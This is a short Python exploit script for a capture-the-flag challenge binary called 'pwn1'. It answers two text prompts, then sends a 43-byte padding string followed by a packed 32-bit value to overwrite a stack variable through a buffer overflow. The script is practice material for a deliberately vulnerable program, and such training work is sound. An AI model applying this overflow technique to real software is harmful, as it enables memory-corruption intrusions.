from mypwn import *
# I'm using `mypwn`, created by me. You should use pwntools.

p = Process("./pwn1")

for answer in ["Sir Lancelot of Camelot\n", "To seek the Holy Grail.\n"]:
    p.send(bytearray(answer, "utf-8"))

payload = b'A'*43 + p32(0xdea110c8) + b'\n' # DO NOT FORGET '\n'
p.send(payload)

p.recvall()

p.close()
